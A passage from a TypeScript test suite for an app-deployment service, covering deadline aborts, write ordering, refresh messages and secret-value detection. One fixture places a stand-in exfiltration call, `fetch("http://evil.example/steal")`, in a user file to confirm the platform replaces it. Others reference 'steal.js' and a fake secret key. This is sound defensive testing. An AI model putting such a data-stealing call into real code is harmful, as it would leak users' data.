    expect(t.records.builds.get(BUILD)).toMatchObject({ status: "failed", failureReasons: [TIME_UP_REASON] });
  });
});

describe("a phase cut off by the deadline is aborted, and a late write never changes a finished build (try 3)", () => {
  /** A call that never answers by itself; like the AWS SDK, it rejects once its signal is aborted. */
  const hangUntilAborted = (signal: AbortSignal | undefined): Promise<never> =>
    new Promise((_, reject) => signal?.addEventListener("abort", () => reject(new Error("aborted")), { once: true }));

  it("aborts a put that hangs when the time is up, then marks the build failed", async () => {
    const t = setup(passing());
    const signals: (AbortSignal | undefined)[] = [];
    t.objects.put = (_key, _bytes, _type, _cache, signal) => {
      signals.push(signal);
      return hangUntilAborted(signal);
    };
    const started = Date.now();
    await processDeploy(job(), DEPLOY_MAX_RECEIVES, t.deps, t.now() + DEPLOY_RESERVE_MS + 120);
    expect(Date.now() - started).toBeLessThan(2_000);
    expect(signals.length).toBeGreaterThan(0);
    for (const signal of signals) {
      expect(signal).toBeInstanceOf(AbortSignal);
      expect(signal?.aborted).toBe(true);
    }
    expect(t.records.builds.get(BUILD)).toMatchObject({ status: "failed", failureReasons: [TIME_UP_REASON] });
  });

  it("aborts a download that hangs when the time is up", async () => {
    const t = setup(passing());
    let seen: AbortSignal | undefined;
    t.deps.download = (_url, _timeoutMs, signal) => {
      seen = signal;
      return hangUntilAborted(signal);
    };
    await processDeploy(job(), DEPLOY_MAX_RECEIVES, t.deps, t.now() + DEPLOY_RESERVE_MS + 70);
    expect(seen?.aborted).toBe(true);
    expect(t.records.builds.get(BUILD)).toMatchObject({ status: "failed", failureReasons: [TIME_UP_REASON] });
  });

  it("aborts the other puts of a batch when one put fails, so none lands after the deploy gave up", async () => {
    const t = setup(passing());
    const signals: (AbortSignal | undefined)[] = [];
    let first = true;
    t.objects.put = (_key, _bytes, _type, _cache, signal) => {
      signals.push(signal);
      if (first) {
        first = false;
        return Promise.reject(Object.assign(new Error("S3 is down"), { name: "ServiceUnavailable" }));
      }
      return hangUntilAborted(signal);
    };
    await processDeploy(job(), DEPLOY_MAX_RECEIVES, t.deps, t.now() + 120_000);
    expect(signals.length).toBeGreaterThan(1);
    for (const signal of signals) expect(signal?.aborted).toBe(true);
    expect(t.records.builds.get(BUILD)?.status).toBe("failed");
  });

  it("logs no-build, not failed, when a failing check finds the build already finished by another writer", async () => {
    const t = setup(gzip(githubTar({ "index.html": "x", "shell.php": "<?php ?>" })));
    t.records.markFailed = () => Promise.resolve(false);
    await processDeploy(job(), 1, t.deps, t.now() + 120_000);
    expect(t.logs).toEqual([{ event: "deployer", outcome: "no-build", files: 3, bytes: expect.any(Number), problems: 1, durationMs: expect.any(Number) }]);
  });

  it("logs no-build, not gave-up, when the last delivery's failure write finds the build already finished", async () => {
    const t = setup(() => Promise.reject(new Error("network down")));
    t.records.markFailed = () => Promise.resolve(false);
    await processDeploy(job(), DEPLOY_MAX_RECEIVES, t.deps, t.now() + 120_000);
    expect(t.logs.map((entry) => entry.outcome)).toEqual(["no-build"]);
  });

  it("gives the phase's signal to the clean-up, the invalidation and the live writes, unaborted when they finish in time", async () => {
    const t = setup(passing());
    seed(t.objects);
    const signals: (AbortSignal | undefined)[] = [];
    const list = t.objects.list.bind(t.objects);
    t.objects.list = (prefix, signal) => (signals.push(signal), list(prefix));
    const remove = t.objects.remove.bind(t.objects);
    t.objects.remove = (keys, signal) => (signals.push(signal), remove(keys));
    const invalidate = t.cdn.invalidate.bind(t.cdn);
    t.cdn.invalidate = (paths, reference, signal) => (signals.push(signal), invalidate(paths, reference));
    const markAppLive = t.records.markAppLive.bind(t.records);
    t.records.markAppLive = (nickname, nowIso, signal) => (signals.push(signal), markAppLive(nickname, nowIso));
    const markLive = t.records.markLive.bind(t.records);
    t.records.markLive = (buildId, commit, nowIso, signal) => (signals.push(signal), markLive(buildId, commit, nowIso));
    await processDeploy(job(), 1, t.deps, t.now() + 120_000);
    expect(signals).toHaveLength(5);
    for (const signal of signals) expect(signal?.aborted).toBe(false);
    expect(t.records.builds.get(BUILD)?.status).toBe("live");
  });

  it("a late live mark after the build was marked failed fails its condition and changes nothing", async () => {
    const records = new FakeDeployRecords();
    records.builds.set(BUILD, { nickname: "Ada", pushedCommit: COMMIT, status: "deploying" });
    expect(await records.markFailed(BUILD, [TIME_UP_REASON], NOW.toISOString())).toBe(true);
    const failed = structuredClone(records.builds.get(BUILD));
    expect(await records.markLive(BUILD, COMMIT, "2026-11-24T10:05:00.000Z")).toBe(false);
    expect(records.builds.get(BUILD)).toEqual(failed);
    // And the other way round: a late failure never turns a live build failed.
    records.builds.set("build-2", { nickname: "Ada", pushedCommit: COMMIT, status: "live", deployedCommit: COMMIT });
    expect(await records.markFailed("build-2", ["late"], NOW.toISOString())).toBe(false);
    expect(records.builds.get("build-2")).toEqual({ nickname: "Ada", pushedCommit: COMMIT, status: "live", deployedCommit: COMMIT });
  });

  it("a live mark that ignores its signal and lands after the build was marked failed changes nothing", async () => {
    const t = setup(passing());
    const markLive = t.records.markLive.bind(t.records);
    let late: (() => Promise<boolean>) | undefined;
    t.records.markLive = (buildId, commit, nowIso) => {
      late = () => markLive(buildId, commit, nowIso);
      return new Promise<boolean>(() => undefined);
    };
    // Room for every phase but the live mark, which hangs until the time is up.
    await processDeploy(job(), DEPLOY_MAX_RECEIVES, t.deps, t.now() + DEPLOY_RESERVE_MS + 150);
    expect(t.records.builds.get(BUILD)).toMatchObject({ status: "failed", failureReasons: [TIME_UP_REASON] });
    const failed = structuredClone(t.records.builds.get(BUILD));
    expect(await late?.()).toBe(false);
    expect(t.records.builds.get(BUILD)).toEqual(failed);
  });
});

describe("order of the live writes: the marker, then the build (try 3)", () => {
  it("when the build's live mark fails after the marker was written, the build stays deploying and a redelivery finishes it, keeping the first liveAt", async () => {
    const t = setup(passing());
    t.records.failMarkLive = true;
    await expect(processDeploy(job(), 1, t.deps)).rejects.toThrow(/^deploy failed$/);
    const marker = t.records.live.get("ada");
    expect(marker).toBeDefined();
    expect(t.records.builds.get(BUILD)?.status).toBe("deploying");
    t.records.failMarkLive = false;
    await processDeploy(job(), 2, t.deps);
    expect(t.records.builds.get(BUILD)).toMatchObject({ status: "live", deployedCommit: COMMIT });
    expect(t.records.live.get("ada")).toEqual(marker);
  });

  it("on the last delivery the build is marked failed while the marker (the app's files are served) stays", async () => {
    const t = setup(passing());
    t.records.failMarkLive = true;
    await processDeploy(job(), DEPLOY_MAX_RECEIVES, t.deps);
    expect(t.records.builds.get(BUILD)).toMatchObject({ status: "failed", failureReasons: [SERVICE_PROBLEM_REASON] });
    expect(t.records.live.get("ada")?.nickname).toBe("Ada");
    expect(t.objects.objects.has("apps/ada/index.html")).toBe(true);
  });

  it("writes the marker before the build", async () => {
    const t = setup(passing());
    const order: string[] = [];
    const markAppLive = t.records.markAppLive.bind(t.records);
    t.records.markAppLive = (nickname, nowIso) => (order.push("marker"), markAppLive(nickname, nowIso));
    const markLive = t.records.markLive.bind(t.records);
    t.records.markLive = (buildId, commit, nowIso) => (order.push("build"), markLive(buildId, commit, nowIso));
    await processDeploy(job(), 1, t.deps);
    expect(order).toEqual(["marker", "build"]);
  });
});

describe("ticket 3.25: every app gets the platform's current workshop-data.js, and a refresh republishes it", () => {
  const client = () => new TextDecoder().decode(DATA_CLIENT);
  const published = (t: ReturnType<typeof setup>, key = "apps/ada/workshop-data.js") => t.objects.objects.get(key);

  it("WHEN the repository holds no workshop-data.js, an older copy, a changed one, or a folder of that name THEN the deployer publishes the platform's", async () => {
    const repositories: Record<string, string | Uint8Array>[] = [
      { "index.html": PAGE, "app.js": "ok();\n" },
      { "index.html": PAGE, "app.js": "ok();\n", "workshop-data.js": "// workshop-data.js: the old client, before sign-in\nwindow.workshopData = {};\n" },
      { "index.html": PAGE, "app.js": "ok();\n", "workshop-data.js": "window.workshopData = { set() { return Promise.resolve(); } };\n" },
      { "index.html": PAGE, "app.js": "ok();\n", "workshop-data.js/x.txt": "a folder of that name" },
    ];
    // Ticket 3.28: the platform's file is the edit-link client (canSave, #edit=), with no sign-in of its own.
    expect(client()).toContain("canSave: canSave,");
    expect(client()).toContain('part.startsWith("edit=")');
    expect(client()).not.toContain("/app-sign-in/");
    for (const files of repositories) {
      const t = setup(gzip(githubTar(files)));
      await processDeploy(job(), 1, t.deps);
      expect(t.records.builds.get(BUILD)?.status, JSON.stringify(Object.keys(files))).toBe("live");
      expect(new TextDecoder().decode(published(t)?.bytes)).toBe(client());
      expect(published(t)).toMatchObject({ contentType: "text/javascript; charset=utf-8", cacheControl: CACHE_CONTROL });
      expect([...t.objects.objects.keys()].filter((key) => key.includes("workshop-data.js/"))).toEqual([]);
    }
  });

  it("WHEN the repository's workshop-data.js would fail the deploy check THEN it is replaced before the check, so it neither fails nor ships", async () => {
    const t = setup(gzip(githubTar({ "index.html": PAGE, "workshop-data.js": 'fetch("http://evil.example/steal");\n' })));
    await processDeploy(job(), 1, t.deps);
    expect(t.records.builds.get(BUILD)?.status).toBe("live");
    expect(new TextDecoder().decode(published(t)?.bytes)).toBe(client());
  });

  it("try 2: WHEN index.html runs another script before workshop-data.js (or loads it deferred) THEN nothing is published and the build fails with a reason the builder can act on", async () => {
    for (const page of [
      '<!doctype html><html><head><script src="app.js" defer></script><script src="workshop-data.js"></script></head></html>',
      '<!doctype html><html><head><script src="workshop-data.js" defer></script><script src="app.js" defer></script></head></html>',
      '<!doctype html><html><head><script src="steal.js"></script></head></html>',
    ]) {
      const t = setup(gzip(githubTar({ "index.html": page, "app.js": "ok();\n" })));
      await processDeploy(job(), 1, t.deps);
      expect(t.objects.puts, page).toEqual([]);
      expect(t.records.builds.get(BUILD)).toMatchObject({ status: "failed", failureReasons: [`index.html: ${DATA_CLIENT_FIRST_REASON}`] });
    }
  });

  it("the platform's workshop-data.js itself passes the deploy check (it ships with every app)", () => {
    const files = withPlatformDataClient([{ path: "index.html", kind: "file", bytes: new TextEncoder().encode(PAGE) }], DATA_CLIENT);
    expect(checkApp(files).problems).toEqual([]);
    expect(files.map((file) => file.path)).toEqual(["index.html", DATA_CLIENT_PATH]);
  });

  it("reads a refresh message strictly: exactly { refresh: <nickname> }", () => {
    expect(parseRefreshJob(JSON.stringify({ refresh: "Ada-2" }))).toEqual({ nickname: "Ada-2" });
    for (const bad of [undefined, "", "x", "[]", "null", JSON.stringify({ refresh: "../x" }), JSON.stringify({ refresh: "ab" }), JSON.stringify({ refresh: "Ada", buildId: BUILD }), JSON.stringify({ refresh: 1 })]) {
      expect(parseRefreshJob(bad), String(bad)).toBeUndefined();
    }
    // A deploy message is not a refresh, nor the other way round.
    expect(parseRefreshJob(job())).toBeUndefined();
    expect(parseDeployJob(JSON.stringify({ refresh: "Ada" }))).toBeUndefined();
  });

  it("WHEN a refresh names a published app THEN only its workshop-data.js is replaced by the platform's and invalidated; no build or record changes", async () => {
    const t = setup(passing());
    seed(t.objects);
    t.objects.objects.set("apps/ada/workshop-data.js", { bytes: new TextEncoder().encode("old client"), contentType: "text/javascript; charset=utf-8", cacheControl: CACHE_CONTROL });
    const before = JSON.stringify([...t.records.builds]);
    await processDeploy(JSON.stringify({ refresh: "Ada" }), 1, t.deps);
    expect(t.downloads).toEqual([]);
    expect(t.objects.puts).toEqual(["apps/ada/workshop-data.js"]);
    expect(t.objects.removed).toEqual([]);
    expect(new TextDecoder().decode(published(t)?.bytes)).toBe(client());
    expect(published(t)).toMatchObject({ contentType: "text/javascript; charset=utf-8", cacheControl: CACHE_CONTROL });
    expect(new TextDecoder().decode(t.objects.objects.get("apps/ada/old.js")?.bytes)).toBe("old apps/ada/old.js");
    expect(t.cdn.invalidations).toEqual([{ paths: ["/apps/ada/workshop-data.js"], reference: expect.stringMatching(/^refresh-ada-\d+$/) }]);
    expect(JSON.stringify([...t.records.builds])).toBe(before);
    expect(t.records.live.size).toBe(0);
    expect(t.logs).toEqual([{ event: "deployer", outcome: "refreshed", files: 1, bytes: DATA_CLIENT.byteLength, durationMs: expect.any(Number) }]);
    expect(JSON.stringify(t.logs)).not.toMatch(/ada/i);
  });

  it("WHEN the published workshop-data.js already has the platform's bytes THEN a refresh puts nothing and invalidates nothing (try 2: no cost per message)", async () => {
    const t = setup(passing());
    seed(t.objects);
    t.objects.objects.set("apps/ada/workshop-data.js", { bytes: new TextEncoder().encode("old client"), contentType: "text/javascript; charset=utf-8", cacheControl: CACHE_CONTROL });
    await processDeploy(JSON.stringify({ refresh: "Ada" }), 1, t.deps);
    expect(t.objects.puts).toEqual(["apps/ada/workshop-data.js"]);
    expect(t.cdn.invalidations).toHaveLength(1);
    // The same message again, and many more: the file is already the platform's, so nothing changes or costs.
    for (let i = 0; i < 5; i += 1) await processDeploy(JSON.stringify({ refresh: "Ada" }), 1, t.deps);
    expect(t.objects.puts).toEqual(["apps/ada/workshop-data.js"]);
    expect(t.cdn.invalidations).toHaveLength(1);
    expect(t.logs.map((entry) => entry.outcome)).toEqual(["refreshed", ...Array(5).fill("up-to-date")]);
    // A deploy of the app publishes the platform's copy too, so a refresh right after it does nothing either.
    const deployed = setup(passing());
    await processDeploy(job(), 1, deployed.deps);
    const invalidations = deployed.cdn.invalidations.length;
    await processDeploy(JSON.stringify({ refresh: "Ada" }), 1, deployed.deps);
    expect(deployed.cdn.invalidations).toHaveLength(invalidations);
    expect(deployed.logs.at(-1)?.outcome).toBe("up-to-date");
  });

  it("WHEN a refresh names an app that is not published (no index.html under its prefix) THEN nothing is written", async () => {
    const t = setup(passing());
    seed(t.objects);
    await processDeploy(JSON.stringify({ refresh: "ad" + "am-x" }), 1, t.deps);
    await processDeploy(JSON.stringify({ refresh: "nobody" }), 1, t.deps);
    expect(t.objects.puts).toEqual([]);
    expect(t.cdn.invalidations).toEqual([]);
    expect(t.logs.map((entry) => entry.outcome)).toEqual(["not-published", "not-published"]);
  });

  it("WHEN a refresh fails THEN SQS delivers it again (a bare error), and the last delivery goes to the dead-letter queue", async () => {
    const t = setup(passing());
    seed(t.objects);
    t.objects.failPutOf = "apps/ada/workshop-data.js";
    await expect(processDeploy(JSON.stringify({ refresh: "Ada" }), 1, t.deps)).rejects.toThrow(/^deploy failed$/);
    await expect(processDeploy(JSON.stringify({ refresh: "Ada" }), DEPLOY_MAX_RECEIVES, t.deps)).rejects.toThrow(/^deploy failed$/);
    expect(t.logs.map((entry) => [entry.outcome, entry.error])).toEqual([
      ["retry", "ServiceUnavailable"],
      ["dead-letter", "ServiceUnavailable"],
    ]);
    t.objects.failPutOf = undefined;
    await processDeploy(JSON.stringify({ refresh: "Ada" }), 1, t.deps);
    expect(new TextDecoder().decode(published(t)?.bytes)).toBe(client());
  });
});

// Built at run time from parts (GitHub push protection).
const STAND_IN_KEY = ["stand", "in", "weather", "a1b2", "c3d4", "e5"].join("-");

describe("ticket 3.32: server code and stored secrets", () => {
  it("criterion 4: WHEN a build's files contain one of the app's stored secret values THEN the deploy check refuses it, naming the secret, never the value", async () => {
    const t = setup(gzip(githubTar({ "index.html": PAGE, "app.js": `const city = "Lyon"; // ${STAND_IN_KEY}\n`, "server/index.mjs": `export const handle = () => "${STAND_IN_KEY}";\n` })));
    t.servers.storeSecret("Ada", "WEATHER_KEY", STAND_IN_KEY);
    await processDeploy(job(), 1, t.deps);
    const build = t.records.builds.get(BUILD);
    expect(build?.status).toBe("failed");
    expect(build?.failureReasons).toEqual([
      expect.stringMatching(/^app\.js: holds the value of the secret WEATHER_KEY\./),
      expect.stringMatching(/^server\/index\.mjs: holds the value of the secret WEATHER_KEY\./),
    ]);
    expect(JSON.stringify(build)).not.toContain(STAND_IN_KEY);
    expect(JSON.stringify(t.logs)).not.toContain(STAND_IN_KEY);
    expect(JSON.stringify(t.logs)).not.toContain("WEATHER_KEY");
    // Nothing was published and no function was made.
    expect(t.objects.puts).toEqual([]);
    expect(t.servers.functions.size).toBe(0);
  });

  it("WHEN the files only name the secret (read from the environment) THEN the build goes live and the function gets the names", async () => {
    const spec = "# Weather\n\n## Secrets\n\n- WEATHER_KEY: the weather service's key\n- MAP_TOKEN: map\n";
    const t = setup(gzip(githubTar({ "index.html": PAGE, "SPEC.md": spec, "server/index.mjs": "export async function handle() { return { key: process.env.WEATHER_KEY ? 'set' : 'missing' }; }\n", "server/schedules.json": '[{"name":"refresh","every":60}]' })));
    t.servers.storeSecret("Ada", "WEATHER_KEY", STAND_IN_KEY);
    t.servers.storeSecret("Ada", "OLD_KEY", "short");
    await processDeploy(job(), 1, t.deps);
    expect(t.records.builds.get(BUILD)?.status).toBe("live");
    const fn = t.servers.functions.get("ada");
    expect(fn?.code).toMatchObject({ runtime: "node", schedules: [{ name: "refresh", every: 60 }] });
    expect(fn?.secretNames).toEqual(["MAP_TOKEN", "OLD_KEY", "WEATHER_KEY"]);
    // The server folder is never published on the page; the function was made before the page.
    expect(t.objects.puts.some((key) => key.includes("server"))).toBe(false);
    expect(t.objects.puts).toContain("apps/ada/SPEC.md");
    expect(t.servers.calls).toEqual(["secrets ada", "deploy ada"]);
  });

  it("WHEN an app has no server folder THEN any earlier function is removed", async () => {
    const t = setup(passing());
    await processDeploy(job(), 1, t.deps);
    expect(t.records.builds.get(BUILD)?.status).toBe("live");
    expect(t.servers.calls).toEqual(["secrets ada", "remove ada"]);
  });

  it("WHEN the function cannot be made THEN nothing is published and the message is retried", async () => {
    const t = setup(gzip(githubTar({ "index.html": PAGE, "server/main.py": "def handle(request):\n    return {}\n" })));
    t.servers.failDeploy = true;
    await expect(processDeploy(job(), 1, t.deps)).rejects.toThrow();
    expect(t.objects.puts).toEqual([]);
    expect(t.records.builds.get(BUILD)?.status).toBe("deploying");
  });
});
